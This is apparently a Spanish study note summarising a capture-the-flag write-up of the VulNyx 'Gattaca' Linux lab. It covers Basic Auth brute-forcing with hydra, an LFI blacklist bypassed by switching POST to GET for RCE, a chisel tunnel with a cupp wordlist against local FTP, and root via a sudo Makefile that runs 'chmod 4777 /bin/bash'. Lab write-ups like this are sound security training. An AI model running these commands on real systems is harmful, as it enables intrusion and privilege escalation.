---
tipo: fuente
autor: "VulNyx"
url: "https://vulnyx.com/"
formato: máquina
leido: 
aliases:
  - VulNyx Gattaca
  - Gattaca
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnyx-gattaca

## De qué va

Máquina **Gattaca** de VulNyx (Linux, Difícil; autor original suraxddq). Cadena **web → root**: Basic Auth por fuerza bruta, un **LFI→RCE** con blacklist evadible por método, un **pivot** por FTP local con diccionario `cupp`, y un privesc por binario `acr` que procesa un **Makefile**.

## Cadena en una línea

`feroxbuster` → `cards.php` (Basic Auth) → `hydra` → `admin:admin12345` → `cards.php?filename=` **LFI** con blacklist **solo en POST** → petición **GET** la evade → `shell_exec` = RCE → www-data → `ftppolicy.txt` (target `i.cassini`, no rockyou) → `cupp` genera diccionario → `chisel` trae el FTP local (21) → `hydra ftp` → `i.cassini:1r3n3!$%` → `sudo acr` procesa un **Makefile** → `chmod 4777 /bin/bash` → `root`.

## Foothold — Basic Auth brute → LFI/RCE

> **Técnica:** [[Autenticación - fuerza bruta]] · [[hydra]] · [[MOC - File inclusion]] · [[LFI con bypass por método HTTP]]
>
> 1. `cards.php` pide **Basic Auth** (401). `hydra -C <defaults> http-get://.../cards.php` → `admin:admin12345`.
> 2. El código lee el archivo con `cat` vía `shell_exec` y tiene una **blacklist solo activa en POST** → mando la petición por **GET** y la evado → **RCE**.
> 3. Enumero procesos con `/proc/$i/cmdline` (veo `vsftpd`). Reverse shell → `www-data`.
> 4. **Confirma:** shell `www-data`.

^foothold

## Pivot — FTP local con cupp + chisel

> **Técnica:** [[Reenvío de puertos local y remoto]] · [[chisel - túnel reverso]] · [[Generación de diccionarios - cupp]] · [[Autenticación - fuerza bruta]]
>
> 1. `ftppolicy.txt` apunta a `i.cassini` y avisa que rockyou no sirve (pass con número + especial). `cupp -i` genera un diccionario desde los datos de Irene Cassini.
> 2. El FTP escucha en `127.0.0.1:21`; lo traigo con `chisel ... R:21:127.0.0.1:21` y `hydra -l i.cassini -P irene.txt 127.0.0.1 ftp` → `1r3n3!$%`.
> 3. **Confirma:** `su i.cassini`; `user.txt`.

^pivot

## Root — binario acr con Makefile

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[acr - ejecución de Makefile como root]]
>
> 1. `sudo -l` → `NOPASSWD: /usr/bin/acr`. `acr -d <archivo>` ya lee archivos privilegiados (lectura de `root.txt`). Para shell: `acr` **procesa un `Makefile`**.
> 2. ```bash
>    echo "chmod 4777 /bin/bash" > Makefile
>    sudo /usr/bin/acr -r Makefile    # error, pero ejecuta el Makefile como root
>    bash -p
>    ```
> 3. **Confirma:** `/bin/bash -p` → `root`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI con bypass por método HTTP]] · [[Generación de diccionarios - cupp]] · [[chisel - túnel reverso]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnyx-gattaca`)
- [ ] Candidato a fila de matriz (`[[MOC - File inclusion]]`): **blacklist de LFI aplicada solo a un método** → cambiar GET/POST (comparte idea con el verb tampering de [[@vulnyx-express]]).
- [ ] Candidato a zettel: **binario que ejecuta un Makefile como root** (`acr -r`) — familia de "sudo-binario que interpreta un archivo que controlás". Enlace naranja arriba.

## Notas

La más difícil de VulNyx migrada. Dos ideas fuertes: un filtro (blacklist LFI) **aplicado solo a un método HTTP** se evade cambiando el verbo; y cuando rockyou no alcanza, **cupp** arma el diccionario desde el OSINT de la víctima (nombre, apodo, empresa + leet). El root es el patrón "sudo-binario que interpreta un archivo que escribís" (acá un Makefile).
